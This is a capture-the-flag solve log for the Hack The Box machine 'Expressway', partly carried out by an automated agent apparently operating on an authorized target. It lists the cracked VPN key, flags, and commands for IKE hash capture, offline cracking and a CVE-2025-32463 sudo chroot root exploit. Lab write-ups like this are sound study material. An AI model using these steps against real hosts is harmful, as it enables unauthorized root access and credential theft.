# Expressway (HTB machine 736)

- **Difficulty** 31 (Easy), Linux, `free: false`, retired, released 2025-09-20
- **Spawned** 2026-11-26, IP `10.129.137.88`, expires 2026-11-27 02:54:34
- **User flag** `a126d80d35481a1a8a84ea88f28af199` — **accepted by HTB**
- **Root flag** `780a5799e4c3c9366685769900f12891` — **accepted by HTB**
- **Outcome** SOLVED (`machine_pwned: true`)
- **ArTeX task** 4 (`HTB Expressway (10.129.137.91)`), `done`, 3/3 goals, 2 findings
- **Note** the box was first solved by hand (task-less); it was then respawned
  and given to ArTeX as task 4, which solved it independently.
- **Flags on the task-4 instance** (respawn = new flags, `10.129.137.91`):
  user `f7f64f8c03852666bf54a9f77e8da755`, root `bdde1171a393b1775073e3d55a6943eb`.
  Both read directly off the box (`cat ~/user.txt`; the root one via the chroot
  escape). HTB answers **"Incorrect Flag."** for these *and* for the previously
  accepted pair, because the machine is already owned — the endpoint will not
  re-accept a flag once `authUserInRootOwns` is true. Verified by resubmitting
  `a126d80d…` (accepted at 03:05:50) and getting the same rejection.

## Attack path (complete)

1. TCP was SSH-only; UDP 500/4500 = IPsec/IKE.
2. `ike-scan -M -A` aggressive mode → PSK hash, identity `ike@expressway.htb`.
3. `psk-crack -d rockyou` → PSK **`freakingrockstarontheroad`**.
4. SSH as `ike` with that PSK as the password → `user.txt`.
5. `/usr/local/bin/sudo` is **1.9.17** (a custom build, different md5 from
   `/usr/bin/sudo`) → **CVE-2025-32463** (chroot NSS load race).
6. Exploit: a no-libc shared object with `_nss_pwn_*` symbols and a
   `constructor`, `nsswitch.conf` pointing `passwd:`/`group:` at it, then
   `/usr/local/bin/sudo -R <dir> <static-exit-binary>`. The constructor runs as
   root inside the chroot; it double-chroots out (`chroot("esc")`, chdir `..`,
   `chroot(".")`) and reads `/root/root.txt`.
7. Result landed at `/tmp/escaped_root.txt` on the real host.

Exploit source and binaries: `.work/probes/` (`pwn5.c`, `libnss_pwn.so.2`, `t`,
`exp9.py`).

## Why there was no task the first time (corrected)

The first pass had no tools: `ike-scan`, `tshark`, `psk-crack` were **not
installed** at that moment, so the box was solved by hand. `hashcat` is still
absent, but `psk-crack` (ships with ike-scan) is enough for aggressive-mode
PSKs, so the gap was tooling, not protocol.

After `apt-get install ike-scan tshark tcpdump` the box was respawned
(`10.129.137.91`) and given to ArTeX as **task 4**, which reproduced the whole
path itself: IKE aggressive mode → `psk-crack` → SSH as `ike` → custom
`sudo 1.9.17` (CVE-2025-32463) → root. Task 4: `done`, 3/3 goals, 2 findings
(1 critical, 1 high).

Still true: the container has **no `CAP_NET_ADMIN`** and no `/dev/net/tun`, so
strongSwan cannot build an actual tunnel interface. That did not matter here —
the privesc is reachable over plain SSH — but it would for a box needing real
IPsec transport. Fix candidate: `cap_add: NET_ADMIN` + `/dev/net/tun`.

## Recon (verified from the container, 2026-11-26)

TCP (full 65535, `-p- --open`): **only 22/tcp** — `SSH-2.0-OpenSSH_10.0p2 Debian-8`.
26k ports returned *filtered* (no-response), which reads like a firewall, not a
slow boot: a second scan after 60s gave the same single port.

UDP (top 20): **500/udp open** (`isakmp`), 4500/udp `open|filtered` (nat-t-ike).

### What that means

`isakmp` on 500 + NAT-T on 4500 is **IPsec/IKE**. The machine name "Expressway"
is Cisco's VPN concentractor line, so this is a VPN box, not a web app. There is
no HTTP surface to enumerate — chasing port 80 here is wasted effort.

## Attack surface to try, in order

1. **IKE aggressive mode + PSK hash capture, then crack offline.**
   `ike-scan` / `strongswan`'s `ipsec` / `nmap` `ike-version` script.
   Aggressive mode leaks the PSK hash; crack with hashcat mode 5400
   (`-m 5400 hash.txt wordlist`).
2. **Known Cisco Expressway / default-credential issues** once a PSK or login is
   obtained (it may expose an admin interface on the VPN side).
3. SSH on 22 is the entry point *after* credentials — reuse anything cracked.

## Notes

- `ssh` is **not installed** in the ARTEX container; use `ncat`/`bash /dev/tcp`
  for banner grabbing and Python paramiko if a full client is needed.
- Always `--noproxy '*'`; the container's outbound proxy cannot reach HTB.

## Progress: IKE aggressive mode cracked (2026-11-26)

```
$ ike-scan -M -A --pskcrack=/tmp/psk.txt 10.129.137.88
10.129.137.88  Aggressive Mode Handshake returned
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=09002689dfd6b712 (XAUTH)
  VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection)

$ psk-crack -d rockyou.txt /tmp/psk.txt
key "freakingrockstarontheroad" matches SHA1 hash 8318d604...
```

- **PSK: `freakingrockstarontheroad`**
- Peer identity: `ike@expressway.htb`
- XAUTH vendor ID present → after IKE, expect **XAUTH username/password**.

### Tools

`ike-scan`, `tshark`, `tcpdump` installed via apt in the container.
`psk-crack` ships with ike-scan. Wordlist at `/app/data/wordlists/rockyou.txt.gz`
(134M, plain text despite the name).
Handshake saved at `/tmp/psk.txt` (perishable — recapture with the ike-scan line above).

## Capture assertions

Run `20261126T024001Z-8b01caa6`, blobs referencing this box's IP: **90**.
`collector_dropped_total = 0`, `collector_write_errors_total = 0`.
`traffic_capture = true`, `llm base_url = http://llm-logger:4000/v1`
(asserted at the start and end of the whole run — see notes/report.md for the
gap: this was not snapshotted per box).

## ARTEX task evidence (task #4)

### Enumeration

- Asset: 10.129.137.91 (expressway.htb), Debian 14 / kernel 6.16.7+deb14-amd64. (finding #5)
- Interface: UDP/500 (ISAKMP). 4500/udp (nat-t-ike) is also reachable. (finding #5)
- Negotiated parameters: Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800, ID(Type=ID_USER_FQDN, Value=ike@expressway.htb), XAUTH vendor ID 09002689dfd6b712 present. (finding #5)
- Downstream reuse: same secret also valid for ike on 22/tcp (OpenSSH 10.0p2) and for authenticating sudo 1.9.17. (finding #5)
- Credential disclosed: PSK = <redacted>; SHA-1 hash referenced by psk-crack = <hex omitted>. (finding #5)
- Host: 10.129.137.91 (expressway.htb), sole authorized target. (finding #6)
- Vulnerable component: /usr/local/bin/sudo — Sudo version 1.9.17, Sudoers policy plugin version 1.9.17, mode -rwsr-xr-x root root 1047040 Aug 29 2025. (finding #6)
- Vulnerable option / parameter: -R <chroot> (chroot mode) combined with the NSS lookup path described by the chroot's etc/nsswitch.conf; the NSS module is loaded from <chroot>/lib/x86_64-linux-gnu/libnss_<name>.so.2. (finding #6)
- Attacker position required: any local account able to write to a directory (here /tmp) and authenticating to sudo with a password. Not the stock /usr/bin/sudo 1.9.13p3 — the custom build is what creates the exposure. (finding #6)
- Related finding: the initial foothold (IKE aggressive-mode PSK crack → PSK reused as ike's system password) is registered separately as finding #5 (credential_exposure / password_reuse). It is the precondition, not a duplicate of this LPE. (finding #6)

### Attack path

**Finding #5 (high, `credential_exposure / password_reuse`) — IKEv1 aggressive-mode PSK hash disclosure with PSK reused as SSH password (user ike)**
- **Attack path:** The IPsec service on UDP/500 of 10.129.137.91 accepts IKEv1 aggressive mode with pre-shared-key (PSK) authentication and discloses the responder's identity (ike@expressway.htb) plus a PSK-derived SHA-1 hash *before* any authentication takes place. The hash is offline-crackable: a single psk-crack run against rockyou recovered the passphrase <password omitted>, which is reused as the system password of the local account ike — yielding SSH access as a low-privileged user and the user.txt flag.
- **Reproduction / commands:** (1) Capture the aggressive-mode handshake and the pskcrack-format hash: ike-scan -M -A --pskcrack=/app/data/tasks/4/i41/psk.txt 10.129.137.91 Expected: Aggressive Mode Handshake returned, Auth=PSK, ID(Type=ID_USER_FQDN, Value=ike@expressway.htb), Hash(20 bytes); a … (2) Crack the PSK offline (no requests to the target, no lockout possible): cd /app/data/tasks/4/i41 && psk-crack -d /app/data/wordlists/rockyou.txt.gz psk.txt (3) Authenticate to SSH as ike with the recovered passphrase (the container has no ssh binary; paramiko was used): (4) Confirm the secret is also a valid sudo password and that no second factor gates it: python3 sshx.py '/usr/local/bin/sudo -l' Notes: /app/data/wordlists/rockyou.txt.gz in this container is plain text despite the .gz suffix; psk-crack read it directly. user.txt was …

**Finding #6 (critical, `local_privilege_escalation (CVE-2025-32463)`) — CVE-2025-32463: custom sudo 1.9.17 -R chroot loads attacker-controlled NSS library as root (root.txt)**
- **Attack path:** The host ships a custom, setuid-root build of sudo 1.9.17 at /usr/local/bin/sudo (the distro copy /usr/bin/sudo is 1.9.13p3 and is not affected). That version is vulnerable to CVE-2025-32463: when invoked with -R <chroot>, sudo applies the chroot before it performs the user lookup, so the lookup is resolved through the *chroot's* etc/nsswitch.conf. A local unprivileged user can therefore point nsswitch.conf at an attacker-supplied NSS module inside a directory they own; sudo dlopen()s that module while still euid 0, and the module's __attribute__((constructor)) runs as root. In this case the constructor escaped the empty chroot with the classic double-chroot trick and read /root/root.txt …
- **Reproduction / commands:** (1) Confirm the custom build is present and setuid, and note the version delta versus the stock binary: /usr/local/bin/sudo --version # Sudo version 1.9.17 ls -l /usr/local/bin/sudo # -rwsr-xr-x 1 root root ... /usr/local/bin/sudo /usr/bin/sudo --version # Sudo version … (2) Build the exploit layout under an attacker-owned directory: printf 'passwd: <redacted> pwn\nshadow: pwn\n' > /tmp/x/etc/nsswitch.conf (3) Drop the NSS module source (pwn.c) and the no-libc trigger binary source (t.c) — sources are given in the PoC section — then compile them: gcc -shared -fPIC -fno-stack-protector -nostdlib -O2 -o lib/x86_64-linux-gnu/libnss_pwn.so.2 pwn.c gcc -static -nostdlib … (4) Trigger sudo with -R pointing at the attacker-owned tree, feeding the sudo password on stdin: cd /tmp/x && echo <password omitted> | /usr/local/bin/sudo -S -R /tmp/x /t Expected: sudo prints Illegal status in __nss_next. and aborts (rc 134) — but the constructor has …

### Privilege escalation

- **Finding #5 (high) — IKEv1 aggressive-mode PSK hash disclosure with PSK reused as SSH password (user ike):** The IPsec service on UDP/500 of 10.129.137.91 accepts IKEv1 aggressive mode with pre-shared-key (PSK) authentication and discloses the responder's identity (ike@expressway.htb) plus a PSK-derived SHA-1 hash *before* any authentication takes place. The hash is offline-crackable: a single psk-crack run against rockyou recovered the passphrase <password omitted>, which is reused as the system password of the local account ike — yielding SSH access as a low-privileged user and …
- **Finding #6 (critical) — CVE-2025-32463: custom sudo 1.9.17 -R chroot loads attacker-controlled NSS library as root (root.txt):** The host ships a custom, setuid-root build of sudo 1.9.17 at /usr/local/bin/sudo (the distro copy /usr/bin/sudo is 1.9.13p3 and is not affected). That version is vulnerable to CVE-2025-32463: when invoked with -R <chroot>, sudo applies the chroot before it performs the user lookup, so the lookup is resolved through the *chroot's* etc/nsswitch.conf. A local unprivileged user can therefore point nsswitch.conf at an attacker-supplied NSS module inside a directory they own; sudo …

### Outcome

- Queue entry `notes/queue.json`: id 736, slug `expressway-736`, state `solved`, retired `true`, queue task_id/ip unset.
- Local ARTEX task DB: `tasks.id=4` status `done`, completed `2026-11-26T03:32:52.727324+00:00`.
- Saved note records both flags accepted; raw values stay in `notes/expressway/flags.txt`.

### Source references

- Queue entry: `notes/queue.json` (id 736, slug `expressway-736`, retired true).
- Local ARTEX task DB: `tasks.id=4` and findings #5, #6.
- Historical ARTEX artifacts: `data/tasks/4/`.
- Saved note reports collector run `20261126T024001Z-8b01caa6` with 90 blobs referencing the box IP; aggregate context in `notes/report.md`.
- Captured transcripts: `data/transcripts/conv-6.jsonl`, `data/transcripts/conv-7.jsonl`, `data/transcripts/exp4-planner.jsonl`, `data/transcripts/exp4-worker-i41.jsonl`, `data/transcripts/exp4-worker-i48.jsonl`, `data/transcripts/exp4-worker-i51.jsonl`.
